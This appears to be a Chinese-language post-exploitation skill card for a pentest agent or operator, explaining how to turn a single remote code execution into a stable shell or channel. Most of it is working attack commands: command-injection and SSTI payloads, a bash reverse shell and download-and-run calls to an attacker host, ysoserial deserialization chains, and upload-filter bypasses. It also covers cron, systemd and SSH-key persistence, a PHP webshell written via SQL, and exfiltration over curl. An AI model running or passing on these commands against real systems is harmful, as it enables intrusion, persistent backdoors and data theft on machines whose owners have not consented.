---
name: rce-landing
aliases: ["命令执行就回了一次", "dnslog只响了一下", "怎么把一次执行变稳定", "传上去了但不确定能跑"]
description: >-
  命令回显拿到一次了但不知道怎么稳住、上传成功但不确定能不能执行、反序列化只回了一次 DNS、
  SSTI 出了 49 下一步怎么办、要把一次性执行变成稳定 shell 时用。
  产出：收口四档判定（exec-once / exec-stable / exec-channel / false-positive）+ 六类入口各自的
  「入口 → 第一次执行 → 变稳 → 变通道」四步命令 + 交给下游的通道与重建命令。
group: postexp
chain_stage: ② → ⑪ 执行收口
version: 1.0.0
---

# RCE 收口：从一次执行到稳定通道

## 一、触发信号

- 某张卡已给到"能执行一次"的证据：命令回显原文（`id`/`whoami`）、OOB 落在 `<COLLAB>`、文件落地且 URL 可访问。
- 下一步需要"还能再执行一次"：命令很长、要传文件、要交互、要边看边改。
- 一次性 payload 塞不下真正要跑的命令：反序列化 gadget 只放得下几十字节、SSTI 表达式有长度上限、注入点 URL 2 KB 到顶。
- 目标侧症状：`sleep 5` 有延迟但 `id` 无回显、上传回 200 但访问 404、`INTO OUTFILE` 报 `secure_file_priv`、写进 `/tmp` 的文件重启即丢、同一个 payload 第二次就不回（一次性 token）。

## 二、判据（收口四档）

| 档位 | 判定（门槛写死） | 记什么 |
|---|---|---|
| `exec-once` | 拿到**一次**命令回显原文（`id`/`whoami`/`uname -a` 任一），但重复发不回来、或不能带参数、或只能跑固定命令 | 入口类型 + 那一次的命令与回显原文 |
| `exec-stable` | 能稳定执行任意命令：**≥3 次不同命令**成功，且至少一条带管道、一条带引号参数 | 三条命令原文 + 三条回显 |
| `exec-channel` | 有可复用通道：上传器 / 内存马 / 隧道 / 定时回连 / SSH key，**断线后按记录的一行命令能重建** | 通道入口 + 监听地址 + 重建命令 + 删除命令 |
| `false-positive` | 只有回显特征没有真实执行：模板只做字符串替换、`system` 被 `disable_functions` 拦而 `popen` 没试、DNS 回调只证明反序列化点、上传回了路径但该路径被重渲染或带下载头 | 排除原因 + 证伪用的那条请求 |

硬门槛：`exec-stable` 必须跑过这两条，只跑过 `id` 一律按 `exec-once` 记：

```bash
id | tr '\n' ' '      # 管道：证明能组合
ls -la "/tmp/a b"     # 引号与空格：证明参数没被剥
```

## 三、命令

### 3.0 两件通用事（六类入口只是换壳，这两条不变）

**长命令怎么过**（三选一，按可用性排序）：

```bash
CMD='id; hostname; uname -a; ls -la "/tmp/a b"'
B64=$(printf %s "$CMD" | base64 -w0)                      # ① 编码：payload 只剩字母数字，过引号与 WAF
printf %s "$CMD" | base64 -w0 | fold -w800 | nl -ba       # ② 分块：长度受限时按 800 字节切，逐块回填
curl -s -o /tmp/.x 'http://<VPS>/x.sh' && bash /tmp/.x    # ③ 落地：先下文件再执行，绕开长度与引号
```

**结果怎么取回**（三选一，按有无回显排）：

```bash
<CMD> | base64 -w0                                    # 回显：抗半行截断与关键字过滤
<CMD> > /var/www/html/p.txt                           # 写文件再读：回显被吃掉时唯一解
<CMD> | curl -s --data-binary @- 'http://<COLLAB>/r'   # OOB：完全无回显（盲执行）时
```

### 3.1 命令注入

1. **入口**：四种分隔符各试一次（`;` `|` `$( )` `%0a`），确认这一下真的在这台机器上执行。
2. **第一次执行**：取一段 `id` 原文（含 `uid=`），不是页面长度变化。
3. **变稳**：payload 里只留一个变量——命令整条 base64 进去；再补管道与引号两条。
4. **变通道**：下发下载器 → 反连 shell 或起 suo5，之后不再依赖注入点。

```bash
curl -s 'http://<TARGET>/tools/ping?host=127.0.0.1;id' | tail -n 5                       # ① 回显原文
B64=$(printf %s 'id|tr "\n" " " ; ls -la "/tmp/a b"' | base64 -w0)                        # ② 变稳
curl -s -G 'http://<TARGET>/tools/ping' --data-urlencode "host=;echo $B64|base64 -d|bash"
B64=$(printf %s 'curl -s http://<VPS>/s5 -o /tmp/.s5 && chmod +x /tmp/.s5 && nohup /tmp/.s5 -l 127.0.0.1:1080 >/dev/null 2>&1 &' | base64 -w0)   # ③ 变通道
curl -s -G 'http://<TARGET>/tools/ping' --data-urlencode "host=;echo $B64|base64 -d|bash"
curl -s -G 'http://<TARGET>/tools/ping' --data-urlencode "host=;bash -c 'bash -i >& /dev/tcp/<VPS>/9001 0>&1'"   # 出网受限：让目标连出来
# Windows：powershell -enc <UTF16LE_B64> 一条到底；cmd /c 的引号层数一次测通，别反复试
```

### 3.2 SSTI

1. **入口**：`{{7*7}}` / `${7*7}` / `#{7*7}` / `<%=7*7%>` / `*{7*7}` 谁回 49 就是哪个引擎。
2. **第一次执行**：对应引擎的单发命令 payload，取一次回显。
3. **变稳**：把命令挪到**另一个参数**上，payload 从此不再改——这是 SSTI 的"稳"。
4. **变通道**：把上传器/内存马写进 web 根，之后走 HTTP 通道，不再依赖模板求值。

```bash
curl -s -G 'http://<TARGET>/report' --data-urlencode 'name={{7*7}}'     # Jinja2 / Twig 系
curl -s -G 'http://<TARGET>/report' --data-urlencode 'name=${7*7}'      # Freemarker / SpEL 系
# ② 一次执行：Jinja2 {{lipsum.__globals__['os'].popen('id').read()}}；Twig1-2 {{['id']|filter('system')}}；Freemarker ${"freemarker.template.utility.Execute"?new()("id")}
# ③ 变稳：payload 固定，命令走 c 参数（长命令 → §3.0 ①，回显 → base64）
curl -s -G 'http://<TARGET>/report' \
  --data-urlencode 'name={{lipsum.__globals__["os"].popen(request.args.c).read()}}' \
  --data-urlencode 'c=id|base64 -w0' | grep -oE '[A-Za-z0-9+/=]{16,}' | head -1 | base64 -d
# ④ 变通道：一次写上传器进 web 根 —— ...popen("echo <B64_OF_UPLOADER>|base64 -d>/var/www/html/u.php").read()
# Twig：{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter(request.args.c)}}（Twig3 无 _self，改用 map('system') 逐条打）
```

### 3.3 Java 反序列化

1. **入口**：先只要一个 DNS 回调（`URLDNS`）——它证明的是"反序列化点"存在，不是"能执行"。
2. **第一次执行**：换可执行 gadget；拿不到回显就写文件到可读目录。
3. **变稳**：上 `JRMPListener`——目标只吃一次 payload，之后换命令只重启 listener。
4. **变通道**：写 jsp 马（冰蝎/哥斯拉）→ 客户端连上 → suo5 隧道；或直接挂内存马。

```bash
java -jar ysoserial.jar URLDNS 'http://<COLLAB>/d1' > /tmp/p1.bin        # ① 只验点
curl -s --data-binary @/tmp/p1.bin -H 'Content-Type: application/x-java-serialized-object' 'http://<TARGET>/api/import'
B64=$(printf %s 'id|base64 -w0' | base64 -w0)                            # ② 免引号免空格，塞得进 gadget
CMD="bash -c {echo,$B64}|{base64,-d}|bash"
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections6 "$CMD"   # ③ 变稳
java -jar ysoserial.jar JRMPClient '<VPS>:1099' > /tmp/p.bin             # 目标只吃这一个包
curl -s --data-binary @/tmp/p.bin -H 'Content-Type: application/x-java-serialized-object' 'http://<TARGET>/api/import'
B64=$(printf %s 'echo <B64_OF_SHELL>|base64 -d >/opt/tomcat/webapps/ROOT/x.jsp' | base64 -w0)   # 无法出网 → 写文件
# gadget 按 classpath 换（CC5/CC6、CommonsBeanutils1、Jdk7u21、Groovy1）；ClassNotFoundException = 缺依赖，换链不换思路
```

### 3.4 上传

1. **入口**：先拿到**确定可访问的落地路径**（响应里的 URL、hash 名、目录回显）。
2. **第一次执行判定**：三条解析路径各试一次——后缀解析 / 配置解析（`.htaccess`、`.user.ini`）/ 包含点。
3. **变稳**：把"传一次执行一次"做成**上传器**（能重复用、能指定内容与路径）。
4. **变通道**：传冰蝎/哥斯拉马 → 客户端实测能连 → suo5 隧道；一次性执行文件取完回显立刻删。

```bash
curl -s -F 'file=@x.txt;filename=x.jsp' -F 'type=image/png' 'http://<TARGET>/api/upload' | head -c 300
curl -s -o /dev/null -w 'direct:%{http_code}\n' 'http://<TARGET>/upload/2026/x.jsp'   # 后缀解析
curl -s -o /dev/null -w 'cfg:%{http_code}\n'    'http://<TARGET>/upload/.htaccess'     # 配置解析（.user.ini 同理）
curl -s 'http://<TARGET>/index.php?page=../upload/2026/x.jpg' | head -c 200            # 包含点
# 后缀变体逐个对状态码与 body 首行：.jsp;.jpg / .jsp%00.jpg / .jsp. / .jsp::$DATA（Windows）/ 双扩展 / 大小写 / Content-Type 覆盖
```

### 3.5 任意写

1. **入口**：写 cron / `authorized_keys` / 服务配置 / web 根，先落一个"到点吐回显"的载荷。
2. **第一次执行**：等触发（cron 60 s 级、服务重启、计划任务），从 web 根或 `<COLLAB>` 取回显。
3. **变稳**：换更稳的落点——systemd timer / 自启服务（重启仍在，不依赖 cron 是否在跑）。
4. **变通道**：SSH 公钥直接进来（比任何马都稳），或落地反连；清掉前两个临时落点。

```bash
echo '* * * * * root bash -c "id|base64 -w0 > /var/www/html/p.txt"' > /etc/cron.d/updchk   # ① 落点（文件名不能带点）
sleep 70; curl -s 'http://<TARGET>/p.txt' | base64 -d                                      # ② 取回显
printf '[Service]\nType=oneshot\nExecStart=/bin/bash -c "id|curl -s --data-binary @- http://<COLLAB>/s"\n[Install]\nWantedBy=multi-user.target\n' > /etc/systemd/system/upd.service; systemctl enable --now upd.service   # ③ 变稳
echo '<PUBKEY>' >> /root/.ssh/authorized_keys; ssh -i <KEY> root@<TARGET> 'id'              # ④ 变通道（判据：uid=0）
rm -f /etc/cron.d/updchk /var/www/html/p.txt                                                # 清临时落点
# /tmp、/dev/shm、容器可写层重启即丢；要"下次还在"就落到 /var/lib、/etc，落完用 cat / systemctl cat 读回来确认
```

### 3.6 SQL 写文件

1. **入口**：`SELECT @@secure_file_priv, @@datadir` 判能写哪；`INTO OUTFILE` 报错就换目录再试。
2. **第一次执行**：落一个最小执行文件到 web 根，`curl` 一次证明"可访问 + 可执行"。
3. **变稳**：把写文件能力做成上传器（写一个收表单的上传脚本），之后不再拼 SQL。
4. **变通道**：落 webshell → suo5；`--os-shell` / UDF 那条归 `db-privesc`，本卡不碰。

```bash
mysql -h <TARGET> -u <USER> -p'<PASS>' -e "SELECT @@secure_file_priv, @@datadir;"        # 空=任意目录；非空=只能写该目录
mysql -h <TARGET> -u <USER> -p'<PASS>' -e "SELECT '<?php system(\$_GET[1]);?>' INTO OUTFILE '/var/www/html/x.php';"
curl -s 'http://<TARGET>/x.php?1=id' | head -c 200                                        # 判据：回 uid=
```

## 四、升级路径

| 现在手上是 | 下一步 | 交给谁 |
|---|---|---|
| `exec-once` | 本卡 §三 对应入口的"变稳"与"变通道"两步 | 本卡 |
| `exec-stable` | 判机器身份（容器/宿主、权限级别、出网），再提权 | `postexp/host-identity-boundary` → `lpe/*` |
| `exec-channel` + 内网可达 | 建隧道、铺内网面 | `postexp/tunnel-c2` → `internal-pivot-scan` |
| `exec-channel` + 磁盘不能留文件 | 换内存马，删掉落地文件后仍能执行 | `postexp/memory-shell-implant` |
| `exec-channel` + 要重启后还在 | 持久化落地（cron/systemd/ssh key 的正式版） | `postexp/linux-persistence` |
| 只能写文件、执行不了 | 换落点（cron / authorized_keys / systemd timer / 包含点） | 本卡 §3.5 + `arbitrary-write-to-rce` |
| 只有一次、无回显无出网 | 只能 OOB 单字节带数据 | `postexp/exfil` 窄通道段 |

交给下游的最小字段（缺一项下游就得重打）：`目标` | `入口类型` | `档位` | `执行命令原文` | `权限（uid/用户）` | `通道（WebShell URL / 监听地址）` | `重建命令` | `删除命令` | `原始请求文件`。

## 五、常见假阴性（这几条最容易判成"打不动"）

1. **`disable_functions` 拦了 `system` 就判死**：`popen` / `proc_open` / `shell_exec` / `pcntl_exec` / `passthru` 是分开禁的，逐个试 `echo shell_exec('id');`；`php -i | grep disable_functions` 看真实清单。
2. **模板只做了字面替换**：`{{7*7}}` 回 `{{7*7}}` 原文（没求值）就不是 SSTI；回 `49` 但读变量被过滤，换 read 链继续。
3. **反序列化只到 DNS 没到执行**：`URLDNS` 任何 `readObject` 都触发，只证明点存在；要证明执行得换命令 gadget，或看到文件真的落了。
4. **上传可写不可执行但有包含点**：直接访问 404 不等于废了，`?page=../upload/x.jpg`、`.user.ini` 的 `auto_prepend_file`、nginx `alias` 穿越都还能救。
5. **写文件落到只读挂载或 tmpfs**：`mount | grep -E '\(ro,|tmpfs'`、`df -T` 一查就知道；容器可写层与 `/tmp` 重启即丢，回显取到下一秒就没了。
6. **回显被 WAF 过滤掉一半**：`id` 只回 `uid=` 后面没了不是没执行，把输出 base64 再取（§3.0）。
7. **在容器里以为拿到宿主机**：`uid=0` 但 `/.dockerenv` 在、`/proc/1/cgroup` 有 `docker|kubepods`；执行是真的，边界记错后面全错。
8. **`;id` 有效但带引号必失败**：这是"能执行、参数层被过滤"，别急着说点位不行，先 base64 绕一层再测。

## 六、清理与留痕

- 一次性执行文件（jsp/php/tmp 脚本）记**绝对路径 + 删除命令**，取完回显当场删：`rm -f /var/www/html/x.php /tmp/.x`。
- 上传器与内存马记删除方式：上传器删文件 + 删同目录 `.htaccess`/`.user.ini`；内存马按 `postexp/memory-shell-implant` 卸载（只删文件不算清干净）。
- 每次执行留**原始请求 + 回显原文**（不是截图），落 `<RUN>/03-rce.md`，一行一条：

```bash
printf '| 入口 | 目标 | 档位 | 命令原文 | 回显摘要 | 删除命令 |\n|---|---|---|---|---|---|\n' >> <RUN>/03-rce.md
printf '| 命令注入 | http://<TARGET>/tools/ping | exec-stable | echo <B64>|base64 -d|bash | uid=33(www-data) | rm -f /tmp/.x |\n' >> <RUN>/03-rce.md
```

- 顺序：先停通道（suo5 / 反连进程）→ 再删落地文件 → 最后清临时目录与 cron/systemd 单元；反序会留半开连接。
- 报告只认四样：**命令原文、回显原文、重建命令、删除命令**；缺重建命令等于没打通，缺删除命令等于留了后门。

## 七、与相邻卡的分工

入口手法归 `inject/*`（命令注入、SSTI、反序列化、表达式）与 `file/*`（上传、任意写、包含）；提权归 `lpe/*`；本卡只负责"从一次执行到稳定通道"这一段——把入口卡给的那一次回显变成 `exec-stable` / `exec-channel`，并按 §四 的字段交给下游。入口还没打通时回入口卡，别在本卡里重新找点。
